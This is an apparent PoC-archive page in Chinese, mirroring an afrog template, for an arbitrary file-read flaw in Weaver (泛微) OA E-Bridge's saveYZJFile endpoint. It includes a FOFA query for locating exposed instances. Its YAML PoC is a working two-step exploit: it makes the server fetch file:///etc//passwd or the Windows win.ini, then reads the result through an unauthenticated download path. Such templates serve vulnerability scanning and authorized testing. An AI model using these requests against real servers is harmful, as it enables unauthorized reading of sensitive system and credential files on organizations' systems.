---
title: 'e-bridge-saveyzjfile-file-read: 泛微OA E-Bridge saveYZJFile 任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA E Bridge
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-bridge-saveyzjfile-file-read.yaml
biupoc_url: https://poc.biu.life/ti/0wPBdk6Yrhtnysmc0NomnHslVIzKugg8ExP63k1s4N_pOK5fR-9VvET6ie2L9r1Jw_0vprjVwbilThV4IDMYzuVyXMDK6vbdZyYYSeDHVGhUQ-wwCX7Ov5iteBKqqRbB2Q
references:
- https://www.cnblogs.com/pursue-security/p/17775878.html
- https://www.saury.net/1350.html
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Bridge%20saveYZJFile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://blog.csdn.net/Jiajiajiang_/article/details/110390824
- https://github.com/Labster22/fanweiOA-saveYZJFile-EXP
- https://wiki.y1ng.org/0x2_%20%E5%A8%81%E8%83%81%E7%8B%A9%E7%8C%8E/2x3_%E5%88%9D%E5%A7%8B%E8%AE%BF%E9%97%AE/T1190-%E6%B3%9B%E5%BE%AEOA%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96/
- https://www.modb.pro/db/144470
- https://c-hasel.github.io/2022/06/15/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-Bridge%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96/
- https://security.zone.ci/aliyun/ali_nonvd/251970.html
- https://baizesec.github.io/bylibrary/%E6%BC%8F%E6%B4%9E%E5%BA%93/01-CMS%E6%BC%8F%E6%B4%9E/%E6%B3%9B%E5%BE%AE/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-bridge%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E/
- https://blog.csdn.net/qq_36197704/article/details/108980426
- https://www.cnblogs.com/yuzly/p/13677238.html
---

# e-bridge-saveyzjfile-file-read: 泛微OA E-Bridge saveYZJFile 任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0wPBdk6Yrhtnysmc0NomnHslVIzKugg8ExP63k1s4N_pOK5fR-9VvET6ie2L9r1Jw_0vprjVwbilThV4IDMYzuVyXMDK6vbdZyYYSeDHVGhUQ-wwCX7Ov5iteBKqqRbB2Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA E Bridge
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微云桥（e-Bridge）是上海泛微公司在”互联网+”的背景下研发的一款用于桥接互联网开放资源与企业信息化系统的系统集成中间件。泛微云桥存在任意文件读取漏洞，攻击者成功利用该漏洞，可实现任意文件读取，获取敏感信息。fofa: title="泛微云桥e-Bridge"

## PoC

```yaml
id: e-bridge-saveyzjfile-file-read

info:
  name: 泛微OA E-Bridge saveYZJFile 任意文件读取
  author: mvhz81
  severity: high
  verified: true
  description: |-
    泛微云桥（e-Bridge）是上海泛微公司在”互联网+”的背景下研发的一款用于桥接互联网开放资源与企业信息化系统的系统集成中间件。泛微云桥存在任意文件读取漏洞，攻击者成功利用该漏洞，可实现任意文件读取，获取敏感信息。
    fofa: title="泛微云桥e-Bridge"
  tags: e-bridge,file-read
  created: 2023/06/23

rules:
  linux0:
    request:
      method: GET
      path: /wxjsapi/saveYZJFile?fileName=test&downloadUrl=file:///etc//passwd&fileExt=txt
    expression: response.status == 200 && response.body.bcontains(b'"isencrypt":') && response.body.bcontains(b'"isdelete":')
    output:
      search: '"\\\"id\\\"\\:\\\"(?P<var>.+?)\\\"\\,".bsubmatch(response.body)'
      var: search["var"]
  linux1:
    before_sleep: 2
    request:
      method: GET
      path: /file/fileNoLogin/{{var}}
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
    stop_if_match: true
  windows0:
    request:
      method: GET
      path: /wxjsapi/saveYZJFile?fileName=test&downloadUrl=file:///c://windows/win.ini&fileExt=txt
    expression: response.status == 200  && response.body.bcontains(b'"isencrypt":') && response.body.bcontains(b'"isdelete":')
    output:
      search2: '"\\\"id\\\"\\:\\\"(?P<var>.+?)\\\"\\,".bsubmatch(response.body)'
      var: search2["var"]
    stop_if_mismatch: true
  windows1:
    before_sleep: 2
    request:
      method: GET
      path: /file/fileNoLogin/{{var}}
    expression: response.status == 200 && (response.body.bcontains(b"for 16-bit app support") || response.body.bcontains(b"[extensions]"))
expression: (linux0() && linux1()) || (windows0() && windows1())
```

独立文件：[`pocs/2025/2025_e-bridge-saveyzjfile-file-read-泛微oa-e-bridge-saveyzjfile-任意文件读取.yaml`](../../pocs/2025/2025_e-bridge-saveyzjfile-file-read-泛微oa-e-bridge-saveyzjfile-任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-bridge-saveyzjfile-file-read.yaml
- https://www.cnblogs.com/pursue-security/p/17775878.html
- https://www.saury.net/1350.html
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Bridge%20saveYZJFile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://blog.csdn.net/Jiajiajiang_/article/details/110390824
- https://github.com/Labster22/fanweiOA-saveYZJFile-EXP
- https://wiki.y1ng.org/0x2_%20%E5%A8%81%E8%83%81%E7%8B%A9%E7%8C%8E/2x3_%E5%88%9D%E5%A7%8B%E8%AE%BF%E9%97%AE/T1190-%E6%B3%9B%E5%BE%AEOA%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96/
- https://www.modb.pro/db/144470
- https://c-hasel.github.io/2022/06/15/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-Bridge%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96/
- https://security.zone.ci/aliyun/ali_nonvd/251970.html
- https://baizesec.github.io/bylibrary/%E6%BC%8F%E6%B4%9E%E5%BA%93/01-CMS%E6%BC%8F%E6%B4%9E/%E6%B3%9B%E5%BE%AE/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-bridge%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E/
- https://blog.csdn.net/qq_36197704/article/details/108980426
- https://www.cnblogs.com/yuzly/p/13677238.html
